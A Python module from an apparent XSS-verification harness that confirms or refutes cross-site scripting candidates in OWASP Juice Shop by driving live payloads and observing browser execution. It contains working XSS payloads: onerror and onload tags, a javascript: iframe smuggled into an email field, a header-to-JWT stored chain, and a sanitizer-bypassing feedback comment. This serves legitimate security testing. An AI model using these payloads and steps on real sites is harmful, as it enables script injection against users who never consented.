"""
strategies.py -- branch confirmation strategy on evidence_kind, as the prompt demands.

Each strategy returns a ConfirmResult built through the honest constructors in result.py,
so the no-false-CONFIRMED / no-false-REFUTED invariants are enforced at construction.

Design rules baked in here:
  * CONFIRMED is only ever returned after OBSERVED execution (BrowserOracle saw a dialog
    / sentinel).  Strong static reachability alone yields INCONCLUSIVE("reachable, not
    yet executed"), never CONFIRMED.
  * REFUTED requires POSITIVE evidence (a constant/non-attacker argument, a test-only
    file, a non-string sink argument, or a guard proven sound on THIS payload).
  * static_sink_only is NEVER called "safe".  It is either REFUTED with positive
    evidence, or INCONCLUSIVE with a specific blocker -- the prompt forbids dismissing it.
"""
from __future__ import annotations

import os
import re
import time

from . import sanitizers, transforms, headers
from .result import ConfirmResult, Evidence, EvidenceStrength, Verdict
from .runtime import (ApiClient, BrowserOracle, MARKER, NESTED_BYPASS,
                      make_token, xss_payload, nested_bypass_payload)
from .identities import IdentityProvider


class Context:
    def __init__(self, *, base, allow, juice_root, live, engines=None):
        self.base = base
        self.allow = allow
        self.juice_root = juice_root          # .../juice-shop
        self.frontend_dir = os.path.join(juice_root, "frontend") if juice_root else None
        self.node_modules = os.path.join(juice_root, "node_modules") if juice_root else None
        self.live = live                      # is the target actually up?
        self.api = ApiClient(base, allow) if live else None
        self.browser = BrowserOracle(base, allow) if live else None
        self.identities = IdentityProvider(self.api) if live else None
        # Stage 3: which browser engines can actually confirm here. A CONFIRMED is scoped
        # to the engine(s) that observed it -- a Chromium dialog is not a WebKit claim.
        self.engines = engines if engines is not None else (["chromium"] if live else [])
        self._csp = None

    def observe_matrix(self, path, *, pre=None, settle_ms=4000, advance_gallery=False,
                       expect=None, interact=None):
        """Run the oracle across every available engine, attributing execution to the
        per-candidate `expect` token. Returns {engine: {...}} plus '_engines_confirmed'
        (engines where the EXPECTED token fired, not merely any dialog)."""
        out = {}
        for eng in self.engines:
            try:
                oracle = BrowserOracle(self.base, self.allow, engine=eng)
                out[eng] = oracle.observe(path, pre=pre, settle_ms=settle_ms,
                                          advance_gallery=advance_gallery, expect=expect,
                                          interact=interact)
            except Exception as e:
                out[eng] = {"executed": False, "dialogs": [], "error": repr(e)}
        out["_engines_confirmed"] = [e for e, r in out.items()
                                     if isinstance(r, dict) and r.get("executed")]
        return out

    def read_server_source(self, relpath: str) -> str | None:
        if not self.juice_root:
            return None
        p = os.path.join(self.juice_root, relpath)
        try:
            return open(p, encoding="utf-8", errors="replace").read()
        except Exception:
            return None

    def csp(self):
        if self._csp is None and self.live:
            try:
                self._csp = headers.evaluate_csp(headers.fetch_headers(self.base + "/"))
            except Exception:
                self._csp = {"present": False, "verdict_hint": "unknown"}
        return self._csp or {"present": False, "verdict_hint": "unknown"}


# ---------------------------------------------------------------------------
# static_fully_modeled : known source + fully modelled path -> drive & observe
# ---------------------------------------------------------------------------
def confirm_fully_modeled(cand, ctx: Context) -> ConfirmResult:
    # The one fully-modeled candidate: search-result ?q= -> bypassSecurityTrustHtml.
    if "search-result" in cand.component and "filterTable" not in cand.sink_code and ":144" in cand.sink_at:
        if not ctx.live:
            return ConfirmResult.inconclusive(
                cand, blocker="target not running; fully-modeled reflected flow is "
                "runtime-ready but no live instance to observe execution.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="fully_modeled/runtime",
                evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "static_path",
                          "complete source->sink path: route.snapshot.queryParams.q -> "
                          "bypassSecurityTrustHtml(queryParam)")])
        token = make_token("search"); payload = xss_payload(token)
        m = ctx.observe_matrix("/#/search?q=" + _enc(payload), settle_ms=3500, expect=token)
        csp = ctx.csp()
        confirmed_on = m["_engines_confirmed"]
        mit = headers.classify_sink_mitigation(cand.sink_code, cand.sink_label, csp)
        if confirmed_on:
            return ConfirmResult.confirmed(
                cand,
                poc={"type": "reflected_dom_xss",
                     "url": f"{ctx.base}/#/search?q=" + _enc(payload),
                     "payload": payload, "token": token, "identity": "anonymous",
                     "engines_confirmed": confirmed_on,
                     "observed": {e: m[e]["matched"] for e in confirmed_on},
                     "non_destructive": "payload pops a dialog that is auto-dismissed"},
                evidence=[
                    Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                             f"alert fired, engines={confirmed_on}", m),
                    Evidence(EvidenceStrength.STRONG_STATIC, "sink_mitigation",
                             f"{mit['posture']}: {mit['reason']}", mit),
                ],
                strategy="fully_modeled/runtime",
                notes=f"Reflected DOM XSS from ?q=. Engine scope: {confirmed_on}.")
        return ConfirmResult.inconclusive(
            cand, blocker=f"drove ?q= payload but observed no execution (engines={ctx.engines}); "
            "manual review (payload shape, encoding, or template binding).",
            strategy="fully_modeled/runtime")
    # generic fully-modeled fallback
    return ConfirmResult.inconclusive(
        cand, blocker="fully-modeled but no specific runtime driver for this sink; "
        "manual runtime confirmation required.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="fully_modeled/generic",
        evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "static_path",
                  "source and path fully modelled by Stage 1")])


# ---------------------------------------------------------------------------
# static_opaque : resolve the NAMED transform, then prove the chain
# ---------------------------------------------------------------------------
def confirm_opaque(cand, ctx: Context) -> ConfirmResult:
    named = cand.opacity_detail.get("transforms", []) or []
    ev: list[Evidence] = []

    # 1) resolve the transform's behaviour (transport vs sanitizer)
    transform_is_transport = False
    if any(t in ("jwtDecode", "jwt_decode") for t in named) and ctx.frontend_dir:
        probe = transforms.probe_jwt_decode(ctx.frontend_dir)
        if probe and probe.get("preserved_verbatim"):
            transform_is_transport = True
            ev.append(Evidence(EvidenceStrength.OBSERVED, "transform_resolved",
                      f"ran pinned jwt-decode@{probe.get('version')} on a marker payload; "
                      f"returned verbatim -> pure transport, NOT a sanitizer.", probe))
    if not transform_is_transport:
        klass = {t: transforms.classify_named(t) for t in named}
        if all(v == "transport" for v in klass.values()) and klass:
            transform_is_transport = True
            ev.append(Evidence(EvidenceStrength.ASSUMED, "transform_classified",
                      f"named transform(s) {named} classified as transport (could not execute)."))
        else:
            return ConfirmResult.inconclusive(
                cand, blocker=f"named transform(s) {named} not resolved to transport/sanitizer; "
                "cannot rule the opaque step benign.",
                strategy="opaque/transform", evidence=ev)

    # 2) the chain: last-login-ip = True-Client-IP header -> stored -> JWT -> jwtDecode -> sink
    if "last-login-ip" in cand.component:
        if not ctx.live:
            return ConfirmResult.inconclusive(
                cand, blocker="opaque transform resolved as transport (path not sanitised), "
                "but no live target to observe execution of the header->JWT->sink chain.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="opaque/runtime", evidence=ev)
        email = f"xss{int(time.time())}@test.local"; pw = "Passw0rd!23"
        ctx.api.register(email, pw)
        st, tok = ctx.api.login(email, pw)
        if not tok:
            return ConfirmResult.inconclusive(cand, blocker="could not obtain auth token to drive saveLoginIp.",
                                              strategy="opaque/runtime", evidence=ev)
        token = make_token("lastloginip"); payload = xss_payload(token)
        ctx.api.save_login_ip(tok, payload)
        st2, tok2 = ctx.api.login(email, pw)
        data = ctx.api.jwt_data(tok2) if tok2 else {}
        if data.get("lastLoginIp") != payload:
            return ConfirmResult.inconclusive(
                cand, blocker=f"header did not round-trip into JWT verbatim (got {data.get('lastLoginIp')!r}); "
                "server may sanitize in this config.", strategy="opaque/runtime", evidence=ev)
        ev.append(Evidence(EvidenceStrength.OBSERVED, "cross_tier_reachability",
                  "True-Client-IP header stored unsanitised and reflected verbatim into the "
                  "server-issued JWT data.lastLoginIp.", {"jwt_lastLoginIp": data.get("lastLoginIp")}))
        m = ctx.observe_matrix("/#/privacy-security/last-login-ip",
                               pre=lambda pg: pg.evaluate("t=>localStorage.setItem('token',t)", tok2),
                               settle_ms=4500, expect=token)
        confirmed_on = m["_engines_confirmed"]
        if confirmed_on:
            return ConfirmResult.confirmed(
                cand,
                poc={"type": "stored_header_dom_xss_via_jwt", "identity": "user",
                     "engines_confirmed": confirmed_on, "token": token,
                     "steps": ["register+login", f"GET /rest/saveLoginIp with True-Client-IP: {payload}",
                               "re-login to mint JWT carrying payload",
                               "open /#/privacy-security/last-login-ip"],
                     "payload": payload, "observed": {e: m[e]["matched"] for e in confirmed_on},
                     "non_destructive": "dialog auto-dismissed"},
                evidence=ev + [Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                               f"alert fired on last-login-ip page, engines={confirmed_on}", m)],
                strategy="opaque/runtime",
                notes=f"Opaque jwtDecode is transport-only; source is the True-Client-IP header. "
                      f"Engine scope: {confirmed_on}.")
        return ConfirmResult.inconclusive(
            cand, blocker="chain reached JWT verbatim and transform proven benign, but DOM execution "
            "not observed on last-login-ip page; manual review.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="opaque/runtime", evidence=ev)

    return ConfirmResult.inconclusive(
        cand, blocker="opaque transform resolved but no specific chain driver for this component.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="opaque/generic", evidence=ev)


# ---------------------------------------------------------------------------
# static_source_lost : cross-tier reachability via named feeder, then observe
# ---------------------------------------------------------------------------
def confirm_source_lost(cand, ctx: Context) -> ConfirmResult:
    feeders = " ".join(cand.feeding_http_calls).lower()

    # --- about: feedbackService.find() -> stored feedback comment (the proven stored XSS)
    if "about" in cand.component and "feedback" in feeders:
        return _confirm_stored_feedback(cand, ctx, observe_path="/#/about",
                                        strategy="source_lost/stored_feedback(about)",
                                        advance_gallery=True)

    # --- administration: same stored feedback, but rendered on the admin page (Stage 3: admin identity)
    if "administration" in cand.component and "feedback" in feeders:
        if not (ctx.live and ctx.identities and ctx.engines):
            ev, _ = _feedback_reachability_evidence(ctx)
            return ConfirmResult.inconclusive(
                cand, blocker="stored feedback value + server-sanitizer bypass proven, but no live "
                "admin session / engine to observe the admin-page render.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/stored_feedback(admin)",
                evidence=ev)
        ev, token = _feedback_reachability_evidence(ctx)  # stores a token-carrying payload
        admin = ctx.identities.admin()
        if not admin.token:
            return ConfirmResult.inconclusive(
                cand, blocker="could not obtain the authorized admin session to view the admin page.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/stored_feedback(admin)",
                evidence=ev)
        # NOTE: the admin page renders BOTH the feedback table and the user-email list, so other
        # payloads can pop dialogs here. `expect=token` attributes execution to THIS feedback only.
        m = ctx.observe_matrix("/#/administration", pre=admin.browser_pre(),
                               settle_ms=5000, expect=token)
        confirmed_on = m["_engines_confirmed"]
        if confirmed_on:
            return ConfirmResult.confirmed(
                cand,
                poc={"type": "stored_xss_via_feedback_admin_view",
                     "identity": "admin", "engines_confirmed": confirmed_on, "token": token,
                     "steps": ["POST /api/Feedbacks with single-pass bypass payload (unique token)",
                               "login as admin", "open /#/administration (feedback table)"],
                     "observed": {e: m[e]["matched"] for e in confirmed_on},
                     "non_destructive": "dialog auto-dismissed"},
                evidence=ev + [Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                               f"stored feedback (token {token}) executed on admin page, identity=admin, "
                               f"engines={confirmed_on}; other dialogs on page ignored by token match.", m)],
                strategy="source_lost/stored_feedback(admin)",
                notes=f"Admin-gated stored XSS, token-attributed. Engine scope: {confirmed_on}.")
        return ConfirmResult.inconclusive(
            cand, blocker=f"admin session loaded the feedback table but THIS feedback's token did not "
            f"fire (engines tried={ctx.engines}); render timing / payload shape — manual review.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/stored_feedback(admin)",
            evidence=ev)

    # --- administration user.email <- userService.find(): email set at registration (Stage 3)
    if "administration" in cand.component and "user" in feeders:
        if not (ctx.live and ctx.identities):
            return ConfirmResult.inconclusive(
                cand, blocker="needs live registration + admin view to settle email injectability.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/admin_email")
        # Try to register a user whose email carries HTML with a UNIQUE token. If the server
        # rejects it, that is POSITIVE evidence the field is not injectable -> REFUTED.
        token = make_token("email")
        payload_email = f'"><iframe src="javascript:alert(`{token}`)">x{int(time.time())%100000}@test.local'
        st, resp = ctx.api.register(payload_email, "Passw0rd!23")
        if st >= 400:
            return ConfirmResult.refuted(
                cand,
                refutation_evidence={"reason": "server rejects an email containing HTML metacharacters "
                                     "(isEmail validation); the admin-rendered email field is not an "
                                     "attacker injection point.",
                                     "attempted_email": payload_email, "status": st,
                                     "server_message": resp if isinstance(resp, str) else None},
                evidence=[Evidence(EvidenceStrength.OBSERVED, "input_rejected",
                          f"POST /api/Users with HTML in email -> HTTP {st}; value never stored.")],
                strength=EvidenceStrength.OBSERVED, strategy="source_lost/admin_email")
        # accepted: observe as admin, attributing execution to THIS email's token only
        # (the admin page also renders feedback comments, which can pop their own dialogs).
        admin = ctx.identities.admin()
        m = ctx.observe_matrix("/#/administration", pre=admin.browser_pre(), settle_ms=4000, expect=token)
        confirmed_on = m["_engines_confirmed"]
        if confirmed_on:
            return ConfirmResult.confirmed(
                cand, poc={"type": "stored_xss_via_email_admin_view", "identity": "admin",
                           "engines_confirmed": confirmed_on, "injected_email": payload_email,
                           "token": token, "observed": {e: m[e]["matched"] for e in confirmed_on},
                           "non_destructive": "dialog auto-dismissed"},
                evidence=[Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                          f"email token {token} executed on admin user list, engines={confirmed_on}; "
                          f"all dialogs seen: {[m[e]['dialogs'] for e in confirmed_on]}", m)],
                strategy="source_lost/admin_email",
                notes=f"Token-attributed (not contaminated by feedback dialogs). Engine scope: {confirmed_on}.")
        return ConfirmResult.inconclusive(
            cand, blocker=f"email with HTML accepted (HTTP {st}) but THIS email's token did not fire on the "
            f"admin list (dialogs seen were from other sinks); manual review of email render/escaping.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/admin_email")

    # --- data-export image captcha: server-GENERATED SVG, not attacker-controlled
    if "data-export" in cand.component and "captcha" in feeders:
        # POSITIVE evidence by READING the server route that produces data.image.
        src = ctx.read_server_source("routes/imageCaptcha.ts")
        proof = _captcha_source_proof(src)
        if proof["conclusive"]:
            return ConfirmResult.refuted(
                cand,
                refutation_evidence={
                    "reason": "the feeding endpoint builds data.image from a server-side "
                              "svg-captcha generated from RANDOM text; no request value reaches it.",
                    "server_route": "routes/imageCaptcha.ts",
                    "image_assignment": proof["image_line"],
                    "request_inputs_into_image": proof["req_into_image"]},
                evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "source_read_not_controllable",
                          "routes/imageCaptcha.ts: image = svgCaptcha.create({...}).data (random); the "
                          "only request dependency is authentication, not image content.",
                          {"image_line": proof["image_line"]})],
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/captcha",
                notes="bypassSecurityTrustHtml on a server-generated random SVG; not an injection point.")
        return ConfirmResult.inconclusive(
            cand, blocker="could not read routes/imageCaptcha.ts to positively prove the captcha "
            "image carries no request input; refusing to REFUTE on assertion alone.",
            strategy="source_lost/captcha")

    # --- data-export userData -> document.write (Stage 4: write-then-read source-control prover)
    if "data-export" in cand.component and ("dataexport" in feeders or "datasubject" in feeders):
        if not (ctx.live and ctx.identities and ctx.engines):
            return ConfirmResult.inconclusive(
                cand, blocker="document.write(userData) renders the actor's own exported data; needs "
                "live write-then-read (set username -> export -> render) to settle.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/data_export")
        res = _dataexport_write_then_read(cand, ctx)
        return res

    # --- track-result orderId: server-GENERATED identifier, not attacker-controlled (Stage 4)
    if "track-result" in cand.component:
        src = ctx.read_server_source("routes/order.ts")
        import re as _re
        gen = None
        if src:
            gen = next((ln.strip() for ln in src.splitlines()
                        if "orderId" in ln and ("randomHexString" in ln or "hash(" in ln)), None)
        if gen and "randomHexString" in gen:
            return ConfirmResult.refuted(
                cand,
                refutation_evidence={
                    "reason": "the orderId rendered by the sink is SERVER-GENERATED at checkout from a "
                              "hash of the email plus random hex; no request field sets it, so it cannot "
                              "carry attacker HTML.",
                    "server_route": "routes/order.ts", "generation": gen,
                    "format": "<4 hex of hash(email)>-<16 random hex>"},
                evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "source_read_not_controllable",
                          f"routes/order.ts: {gen} -> orderId is [hex]-[hex]; no HTML possible.",
                          {"generation": gen})],
                strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/track_result",
                notes="bypassSecurityTrustHtml(`<code>${orderId}</code>`) wraps a server-generated id. "
                      "(A NoSQL-injection path to insert a crafted order would be a different candidate.)")
        return ConfirmResult.inconclusive(
            cand, blocker="could not read routes/order.ts to prove orderId is server-generated; "
            "refusing to REFUTE on assertion alone.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/track_result")

    return ConfirmResult.inconclusive(
        cand, blocker=f"source_lost with feeder(s) {cand.feeding_http_calls or '[]'} not matched to a "
        "reachability driver; manual cross-tier review required.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/generic")


_SANITIZE_LEGACY_SOUNDNESS_ARGUMENT = (
    "STRUCTURAL ARGUMENT (not just 'tried N payloads and failed'): sanitizeLegacy applies "
    "/<(?:\\w+)\\W+?[\\w]/gi to the username string ALONE, in isolation, at write time -- no "
    "other attacker-controlled text is ever concatenated into that same call. For a tag-opener "
    "'<NAME' to be destroyed, the regex needs a word character ANYWHERE later in the string "
    "being scanned (the lazy \\W+? will expand arbitrarily far to find one); it only fails to "
    "destroy a '<NAME' when there is NO word character anywhere after it in the whole "
    "(sanitizer-input) string. But every exploitable construct needs ASCII word characters "
    "after its tag name WITHIN THAT SAME username VALUE: a dangerous attribute name ('src', "
    "'onerror', 'onload', 'onfocus', 'onbegin', 'onstart', 'formaction', ...) is itself "
    "word-character text, and inline script content between an opening and closing tag is "
    "also word-character text. (Unicode-lookalike attribute/tag names don't help an attacker "
    "either way: browsers only bind the special behavior of 'onerror'/'script'/etc. to the "
    "exact ASCII name, so a non-ASCII stand-in the regex's ASCII-only \\w misses is also not "
    "recognized by the browser as the dangerous attribute/tag -- defeating the regex that way "
    "buys nothing.) So any payload that is BOTH a tag-opener AND carries what it needs to be "
    "dangerous hands the regex, at that exact tag-opener's own position, everything the regex "
    "needs to match and destroy it -- independent of decoys or nesting placed before it, "
    "because every '<' is matched as an independent, separate attempt; a decoy can shift WHICH "
    "'<' gets consumed, but cannot prevent the real payload's OWN '<' from being independently "
    "matched using ITS OWN internal word characters moments later. The only tag-openers that "
    "truly survive (empirically: the 'eos_starvation' family below) are bare, attribute-less, "
    "content-less fragments at the very end of the username value -- which cannot be dangerous "
    "by the same logic that let them survive (no word characters after the tag name means no "
    "attribute, no handler, no script content). This is scoped to THIS sink: sanitizeLegacy "
    "applied standalone to the username field. It is not a general claim that sanitizeLegacy "
    "is safe everywhere it might be called, nor about any OTHER data-export field."
)


def _dataexport_write_then_read(cand, ctx: Context) -> ConfirmResult:
    """Can an attacker-set username reach document.write(userData) as executable HTML?
    Set username (via /profile), re-login, export, then reproduce the client sink and observe.

    Round-2 extension of the original Stage-4 6-payload probe (HANDOFF.md's named next step:
    'a real fuzz campaign' for this exact INCONCLUSIVE): generate ~130+ candidates across every
    known regex-defeat FAMILY for sanitizeLegacy's specific pattern (fuzz_sanitizelegacy.py),
    run them all through the REAL regex in a REAL node process, keep the ones that structurally
    survive, and verify EVERY survivor against the REAL running app end to end (register,
    POST /profile, re-login, export, document.write, watch for execution) -- not just the 6
    hand-picked ones. If nothing executes, back the (still non-CONFIRMED) verdict with the
    structural soundness argument above, not merely the trial count."""
    import time as _t
    from . import fuzz_sanitizelegacy as fuzz

    token = make_token("dexp")
    A = f"alert(`{token}`)"
    engine = ctx.engines[0]
    oracle = BrowserOracle(ctx.base, ctx.allow, engine=engine)

    def _try_live(pay: str) -> dict:
        """Full write-then-read round trip against the REAL server for one payload."""
        email = f"dx{int(_t.time()*1000)%10**9}@test.local"; pw = "Passw0rd!23"
        ctx.api.register(email, pw)
        _, t = ctx.api.login(email, pw)
        if not t:
            return {"payload": pay, "fired": False, "error": "no login token"}
        ctx.api.set_username(t, pay)
        _, t2 = ctx.api.login(email, pw)   # re-login so the export token carries the new username
        st, ud = ctx.api.data_export(t2 or t)
        stored = None
        try:
            stored = json.loads(ud).get("username") if ud else None
        except Exception:
            pass
        res = oracle.observe_document_write(ud or "", expect=token, settle_ms=1200)
        return {"payload": pay, "stored_username": stored, "fired": res["executed"]}

    def _confirmed_from(pay: str, stored, res_detail=None) -> ConfirmResult:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "stored_self_xss_via_username_data_export", "identity": "user",
                 "engines_confirmed": [engine], "token": token, "payload": pay,
                 "stored_username": stored,
                 "steps": ["register+login", f"POST /profile username={pay!r}",
                           "re-login", "POST /rest/user/data-export",
                           "client: window.open().document.write(userData)"],
                 "non_destructive": "dialog auto-dismissed; self-context export"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                      f"username payload survived sanitizeLegacy and executed via document.write "
                      f"(token {token})", res_detail or {})],
            strategy="source_lost/data_export",
            notes="Self-XSS: the export renders the actor's OWN data; impact needs chaining "
                  "(CSRF / admin view). Still observed code execution.")

    # 1) the original Stage-4 hand-picked payloads, kept for continuity with REPORT_STAGE4.md
    legacy_payloads = [
        f'<img src=x onerror={A}>', f'<<img src=x onerror={A}>', f'<x><svg onload={A}>',
        f'<svg><animate onbegin={A} attributeName=x>', f'<<a>script>{A}</script>',
        f'<a b<img src=x onerror={A}>',
    ]
    tested = []
    for pay in legacy_payloads:
        r = _try_live(pay)
        tested.append(dict(r, family="stage4_legacy"))
        if r.get("fired"):
            return _confirmed_from(pay, r.get("stored_username"), r)

    # 2) the Round-2 fuzz campaign: ~130+ candidates across 8 dangerous vectors x 17 technique
    # families, probed through the REAL regex (fast, no server) to triage, then every
    # structurally-surviving candidate verified LIVE end to end against the real server.
    campaign = fuzz.run_campaign(token)
    for c in campaign["structurally_promising"]:
        r = _try_live(c["payload"])
        tested.append(dict(r, family=c["family"], predicted_sanitized=c["sanitized"]))
        if r.get("fired"):
            return _confirmed_from(c["payload"], r.get("stored_username"), r)

    fired_any = any(t.get("fired") for t in tested)
    assert not fired_any  # unreachable: every fired=True path already returned CONFIRMED above

    # Nothing executed across the legacy set + every structurally-promising campaign survivor,
    # tested live end to end. Positive evidence, not absence-of-trying: the soundness argument
    # explains WHY no single-string username payload can survive with its dangerous attribute
    # intact, and the campaign is the executed corroboration of that argument across every known
    # defeat family for this exact regex, not 6 hand-picked guesses.
    return ConfirmResult.refuted(
        cand,
        refutation_evidence={
            "reason": "sanitizeLegacy's blocklist regex, applied standalone to the username "
                      "value, structurally cannot leave an exploitable tag-opener intact -- any "
                      "construct carrying the word-character attribute/content it needs to be "
                      "dangerous also hands the regex what it needs to destroy it. See the "
                      "structural argument and campaign evidence.",
            "campaign_total_candidates": campaign["total"],
            "campaign_structurally_promising": len(campaign["structurally_promising"]),
            "live_payloads_tested_end_to_end": len(tested),
            "fired": False},
        evidence=[
            Evidence(EvidenceStrength.STRONG_STATIC, "regex_soundness_argument",
                     _SANITIZE_LEGACY_SOUNDNESS_ARGUMENT, {}),
            Evidence(EvidenceStrength.OBSERVED, "fuzz_campaign_write_then_read",
                     f"{len(legacy_payloads)} Stage-4 payloads + {len(campaign['structurally_promising'])} "
                     f"campaign survivors (of {campaign['total']} generated across 8 dangerous vectors x "
                     f"17 technique families, triaged by running the REAL regex in a REAL node process) "
                     f"each run end-to-end against the live server (register, set username, re-login, "
                     f"export, document.write) -- zero executions.",
                     {"tested": tested}),
        ],
        strength=EvidenceStrength.STRONG_STATIC, strategy="source_lost/data_export",
        notes="Upgraded from the earlier INCONCLUSIVE: that verdict was correct given only 6 "
              "payloads (a trial count is not soundness). The fuzz campaign this round found a "
              "structural reason the regex holds here, not just more failed trials. If a "
              "DIFFERENT calling context for sanitizeLegacy, or a different data-export field, "
              "is in scope, this verdict does not cover those -- see the argument's explicit "
              "scope note.")


def _captcha_source_proof(src: str | None) -> dict:
    """Positively establish that imageCaptcha's `image` is server-random with no request input."""
    if not src:
        return {"conclusive": False, "image_line": None, "req_into_image": None}
    image_line = next((ln.strip() for ln in src.splitlines()
                       if re.search(r"image\s*:\s*captcha\.", ln) or "svgCaptcha.create" in ln), None)
    uses_svgcaptcha = "svgCaptcha.create" in src
    # does any req.* value flow into the image field? (image is assigned from captcha.data only)
    req_into_image = bool(re.search(r"image\s*:\s*[^,\n]*req\.", src))
    return {
        "conclusive": bool(uses_svgcaptcha and image_line and not req_into_image),
        "image_line": image_line,
        "req_into_image": req_into_image,
    }


def _feedback_reachability_evidence(ctx: Context, token: str | None = None):
    """Prove the sanitizer bypass (static) and store a token-carrying feedback (runtime).
    Returns (evidence, token) so the caller can observe for exactly THIS token."""
    ev: list[Evidence] = []
    token = token or make_token("fb")
    payload = nested_bypass_payload(token)
    target_iframe = xss_payload(token)
    # sanitizer soundness: run the pinned sanitize-html, single vs recursive, on THIS payload
    if ctx.node_modules:
        ver = sanitizers.pin_version(ctx.node_modules, "sanitize-html")
        probe = sanitizers.probe_installed(
            ctx.juice_root, "sanitize-html",
            [{"name": "single_pass", "mode": "single", "payload": payload, "target": target_iframe},
             {"name": "recursive", "mode": "recursive", "payload": payload, "target": target_iframe},
             {"name": "naive_single", "mode": "single", "payload": target_iframe, "target": target_iframe}])
        if probe:
            single = next((p for p in probe if p["name"] == "single_pass"), {})
            rec = next((p for p in probe if p["name"] == "recursive"), {})
            ev.append(Evidence(EvidenceStrength.OBSERVED, "sanitizer_soundness",
                      f"pinned sanitize-html@{ver}: single-pass survives={single.get('survives')}, "
                      f"recursive survives={rec.get('survives')} -> guard-as-used is BYPASSABLE, "
                      f"recursive variant is SOUND.", {"version": ver, "probe": probe}))
    if ctx.live:
        r = ctx.api.submit_feedback(payload)
        stored = r[1]["data"]["comment"] if isinstance(r[1], dict) and r[1].get("data") else r[1]
        ev.append(Evidence(EvidenceStrength.OBSERVED, "stored_roundtrip",
                  f"POST /api/Feedbacks stored comment as {stored!r}; iframe survived server sanitizer.",
                  {"stored": stored, "token": token}))
    return ev, token


def _confirm_stored_feedback(cand, ctx: Context, *, observe_path, strategy, advance_gallery) -> ConfirmResult:
    if not ctx.live:
        return ConfirmResult.inconclusive(
            cand, blocker="stored-XSS reachability is strong statically (feedback comment -> trusted "
            "sink) but no live target to observe execution.",
            strength=EvidenceStrength.STRONG_STATIC, strategy=strategy)
    ev, token = _feedback_reachability_evidence(ctx)
    # now observe execution on the rendering page (feedback already stored above), attributed to token
    m = ctx.observe_matrix(observe_path, settle_ms=5000, advance_gallery=advance_gallery, expect=token)
    confirmed_on = m["_engines_confirmed"]
    if confirmed_on:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "stored_xss_via_feedback", "identity": "anonymous",
                 "engines_confirmed": confirmed_on, "token": token,
                 "steps": ["GET /rest/captcha",
                           "POST /api/Feedbacks comment=<nested single-pass bypass carrying token>",
                           f"open {observe_path} and let the feedback render"],
                 "observed": {e: m[e]["matched"] for e in confirmed_on},
                 "non_destructive": "dialog auto-dismissed; feedback row is benign test data"},
            evidence=ev + [Evidence(EvidenceStrength.OBSERVED, "dom_execution",
                           f"token {token} fired while rendering stored feedback, engines={confirmed_on}", m)],
            strategy=strategy,
            notes=f"Cross-tier stored XSS: POST -> sanitize-html(single-pass) bypass -> DB -> "
                  f"feedbackService.find() -> bypassSecurityTrustHtml -> execute. Engine scope: {confirmed_on}.")
    return ConfirmResult.inconclusive(
        cand, blocker="payload stored and sanitizer bypass proven, but execution not observed while "
        "rendering (gallery slide timing / binding). Reachability is proven; manual review of render.",
        strength=EvidenceStrength.STRONG_STATIC, strategy=strategy, evidence=ev)


# ---------------------------------------------------------------------------
# static_sink_only : cheap static triage. NEVER "safe".
# ---------------------------------------------------------------------------
def confirm_sink_only(cand, ctx: Context) -> ConfirmResult:
    code = cand.sink_code or ""
    f = cand.sink_file()

    # (a) test-only files are not in the shipped bundle -> REFUTED (positive: path is a test)
    if f.endswith(".spec.ts") or "/test/" in f or f.endswith(".test.ts"):
        return ConfirmResult.refuted(
            cand,
            refutation_evidence={"reason": "sink is in a test file, not shipped to the browser.",
                                 "file": f},
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "not_shipped",
                      f"{f} is a *.spec.ts test; it is never served to a client.")],
            strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/test_file")

    # (b) setTimeout/Interval where the first arg is a FUNCTION, not a string -> not a code sink
    if "settimeout" in cand.sink_label.lower() or "setinterval" in cand.sink_label.lower() or \
       re.search(r"\bsetTimeout\s*\(|\bsetInterval\s*\(", code):
        if re.search(r"set(Timeout|Interval)\s*\(\s*[A-Za-z_$][\w$]*\s*,", code):
            return ConfirmResult.refuted(
                cand,
                refutation_evidence={"reason": "first argument is a function reference, not a string; "
                                     "setTimeout/Interval only evals its first arg when it is a STRING.",
                                     "code": code},
                evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "non_string_sink",
                          f"{code!r}: first arg is an identifier/function -> no string eval.")],
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/timer_fn")

    # (c) navigation/url sinks whose argument is a compile-time constant / config concat
    if re.search(r"location\.(replace|assign|href)|window\.open", code):
        if _is_constant_url_arg(code):
            return ConfirmResult.refuted(
                cand,
                refutation_evidence={"reason": "navigation target is a compile-time constant built from "
                                     "literals and environment/config, with no attacker-controlled input.",
                                     "code": code},
                evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "constant_arg",
                          f"{code!r}: argument is literal/config, not request-derived.")],
                strength=EvidenceStrength.STRONG_STATIC, strategy="sink_only/constant_url")
        from . import stage5 as _s5
        _r = _s5.confirm_sink_only_backward(cand, ctx)
        if _r is not None:
            return _r
        return ConfirmResult.inconclusive(
            cand, blocker=f"url/navigation sink with a non-constant argument ({code!r}); open-redirect / "
            "javascript-uri potential unresolved -> needs taint of the bound property.",
